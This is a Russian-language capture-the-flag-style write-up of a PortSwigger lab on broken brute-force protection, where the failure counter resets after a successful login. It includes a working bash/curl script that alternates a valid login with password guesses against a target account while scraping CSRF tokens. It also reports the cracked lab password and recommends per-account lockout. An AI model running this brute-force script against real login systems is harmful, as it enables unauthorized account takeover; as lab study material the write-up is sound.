# Authentication — Broken Brute-Force Protection, IP Block

**Platform:** PortSwigger WSA | **Category:** Web / Authentication | **Difficulty:** Practitioner | **Date:** 2026-05-16 | **Status:** ✅

---

## Target
- **Host:** `0a2f00c0049a89ba8077598b00c900c0.web-security-academy.net`
- **Уязвимость:** IP-блокировка сбрасывается при успешной аутентификации

---

## Суть

Сервер блокирует IP после нескольких неудачных попыток. Но счётчик ошибок сбрасывается при каждом успешном логине. Чередуя попытку для `carlos` (неверный пароль) с валидным логином `wiener:peter`, обходим блокировку и перебираем весь wordlist.

---

## Разведка

- `POST /login` — форма с CSRF токеном
- После ~3 неверных попыток → 403 / сообщение о блокировке IP
- Успешный логин своим аккаунтом сбрасывает счётчик

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | Уязвимая форма входа |

---

## Эксплуатация

### Шаги
1. Для каждого пароля из wordlist:
   - Логинимся `wiener:peter` → счётчик ошибок сброшен
   - Логинимся `carlos:<password>` → проверяем ответ
2. При ответе с `Log out` — пароль найден

### Итоговый пейлоад
```bash
LAB="https://<lab>.web-security-academy.net"

while IFS= read -r pass; do
  # Сброс счётчика
  CSRF=$(curl -s -c /tmp/c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
  curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST "$LAB/login" \
    -d "username=wiener&password=peter&csrf=${CSRF}" -o /dev/null
  
  # Попытка carlos
  CSRF=$(curl -s -c /tmp/c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
  RESP=$(curl -s -c /tmp/c.txt -b /tmp/c.txt -X POST "$LAB/login" \
    -d "username=carlos&password=${pass}&csrf=${CSRF}" -L)
  
  if echo "$RESP" | grep -q "Log out"; then
    echo "PASSWORD: $pass"; break
  fi
done < passwords.txt
```

---

## Лут

| Что | Значение |
|-----|----------|
| carlos password | `biteme` |

---

## Вывод

- IP-блокировка, сбрасываемая при успешном логине — обходится чередованием своего аккаунта
- Правильная защита: блокировка должна быть привязана к аккаунту, а не только к IP; счётчик не должен сбрасываться при чужом успешном логине

---

## Пейлоады на будущее

```bash
# Паттерн bypass IP block: чередовать валидный логин + целевой аккаунт
for pass in $(cat passwords.txt); do
  login wiener:peter   # сброс счётчика
  login carlos:$pass   # целевая попытка
done
```

---

## References
- https://portswigger.net/web-security/authentication/password-based
